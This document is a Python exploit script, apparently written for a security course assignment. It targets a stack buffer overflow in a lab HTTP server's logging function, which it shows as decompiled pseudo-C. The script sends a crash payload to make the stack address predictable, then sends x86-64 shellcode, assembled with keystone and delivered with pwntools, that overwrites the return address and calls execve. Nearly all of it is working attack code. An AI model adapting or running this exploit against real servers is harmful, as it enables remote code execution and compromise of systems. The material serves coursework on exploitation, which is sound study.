#!/bin/python3

#Pseudo C from IDA FREE
""" __int64 __fastcall log_header(const char *a1, int a2, int *a3)
{
  FILE *v6; // rax
  FILE *v7; // r14
  char s[512]; // [rsp+0h] [rbp-250h] BYREF
  struct sockaddr addr; // [rsp+200h] [rbp-50h] BYREF
  char buf[24]; // [rsp+210h] [rbp-40h] BYREF
  int v12; // [rsp+228h] [rbp-28h]
  socklen_t len[9]; // [rsp+22Ch] [rbp-24h] BYREF

  v12 = 0;
  len[0] = 16;
  if ( getsockname(fd: *a3, &addr, len) != 0 )
    return 0xFFFFFFFFLL;
  if ( inet_ntop(af: 2, cp: &addr.sa_data[2], buf, len: 0x10u) == nullptr )
    return 0xFFFFFFFFLL;
  memset(s, c: 0, n: sizeof(s));
  sprintf(s, format: "== Request from %-15s at fd %-10d\n%s", buf, *a3, a1);
  puts(s);
  v12 = a2;
  v6 = fopen(filename: "../server.log", modes: "a");
  if ( v6 == nullptr )
    return 0xFFFFFFFFLL;
  v7 = v6;
  fprintf(stream: v6, format: "%s\n\n", s);
  fclose(stream: v7);
  return (unsigned int)*a3;
} """

#import requests

# server = "http://10.0.2.15:8080/data.txt"

# with open("test.txt", "rb") as file:
#     response = requests.post(server, data=file, timeout=10)

# print("Status:", response.status_code)
# print(response.text)

from keystone import *
from pwn import *

### CONFIGS ###
server_addr = "10.0.2.15"
port = 8080 
#original_rbp = 0x7ffff7608a00 # The rbp value for a normal execution of log_header when N = 1 (get this with GDB)
original_rbp = 0x7ffff760aa00 # The rbp value for a normal execution of log_header when N = 1 (get this with GDB)
input_buffer_rbp_offset = 0x250 # The input buffer starts at original_rbp-0x250 (see disassembly)
# On a conventional x86-64 stack frame, the saved return address is another 8 bytes above the saved RBP
input_buffer_prefix_len = 49 # The server already adds 49 bytes at the start of the input buffer ("== Request from"...)
message_prefix = b"GET /data.txt HTTP/1.1\r\n" # Start of the valid HTTP request
message_prefix_len = len(message_prefix) #24 bytes


# Wait to copy the executable binary to the remote machine (allowed in scenario 1)
# For example, with scp (see assignment)

# Can't do this anymore
input("Copy the 'executable' binary to 'server_data'. Input anything to continue...")


### CREATE THE CRASH PAYLOAD ###
crash_payload = message_prefix
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(crash_payload) # Extra 8 bytes to account for the caller's rbp
crash_payload += b"q" * padding_size # Add padding to reach the location of the return address
crash_payload += 0xffffffffffffffff.to_bytes(8, "little") # Add the new return address (little endian)
crash_payload += b"\r\n\r\n"


### CREATE THE ATTACK PAYLOAD ###
executable = b"./executab"
placeholder = b"12345678" #8 bytes after executable path for later zero-valued entry
executable_len = len(executable)
placeholder_len = len(placeholder)
# The offset of our injected payload wrt the 'rsp' after entering the shell code
payload_to_rsp_offset = 0x10 + input_buffer_rbp_offset - input_buffer_prefix_len - message_prefix_len
shell_code=f"""
  # Setup execve args
  # Note: when launching a program from a shell, the first command line argument in argv is the command invocation that launched the program.
  # If you do not follow this convention (like in this example), make sure your executable starts processing the program arguments starting at index 0 instead of 1!
  lea rdi, [rsp-{payload_to_rsp_offset}] # Ptr to injected "./executable" string
  lea rsi, [rsp-{payload_to_rsp_offset - executable_len}] # Argv: ptr to placeholder (future NULL ptr to denote an empty array)
  lea rdx, [rsp-{payload_to_rsp_offset - executable_len}] # Envp: we can use the same array as for argv as they are both empty
  # Put a NULL ptr in the placeholder at run time
  xor rax, rax
  mov [rdx], rax
  # Perform the execve syscall Its C equivalent is: execve(filename, argv, envp);
  mov al, 59
  syscall
"""
#RDI	Filename	Pointer to ./executable
#RSI	argv	Pointer to an argument array
#RDX	envp	Pointer to an environment array
#xor rax, rax sets RAX to zero.
#On Linux x86-64, syscall number 59 corresponds to execve

# Assemble the shell code
ks = Ks(KS_ARCH_X86, KS_MODE_64)
encoding, _ = ks.asm(shell_code)

# Build the payload
sc1_exploit = message_prefix
sc1_exploit += executable + placeholder # Add the argument values
sc1_exploit += bytes(encoding) # Add assembled shell code
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(sc1_exploit)
sc1_exploit += b"q" * padding_size
new_retaddr = original_rbp - input_buffer_rbp_offset + input_buffer_prefix_len + message_prefix_len + executable_len + placeholder_len # The new (absolute) return address points to the first byte of the shell code
sc1_exploit += new_retaddr.to_bytes((new_retaddr.bit_length() + 7) // 8, byteorder = "little") # Add the new little endian return address without trailing null bytes
sc1_exploit += b"\r\n\r\n"

# Check for \0 bytes bcs we cannot inject those in this scenario
#If the transmitted payload contains one, the server may stop copying at that point.
if 0 in sc1_exploit:
  print("The payload contains null bytes. Rewrite it to eliminate them!")
  sys.exit(0)


### PERFORM THE ATTACK ###
r = remote(server_addr, port)
r.send(crash_payload) # Send crash payload
#The crash is intended to reset the server's state so the next connection gets a predictable stack address.
# You can read the response using `r.recv()` or `r.recvall()`
print(r.recvall())
sleep(2) # Let the server restart
print("Shellcode address:", hex(new_retaddr))
r = remote(server_addr, port)
r.send(sc1_exploit)
r.shutdown("send")

try:
    print(r.recvall(timeout=3))
except EOFError:
    pass

r.close()
#remote(server_addr, port).send(sc1_exploit) # Send attack payload
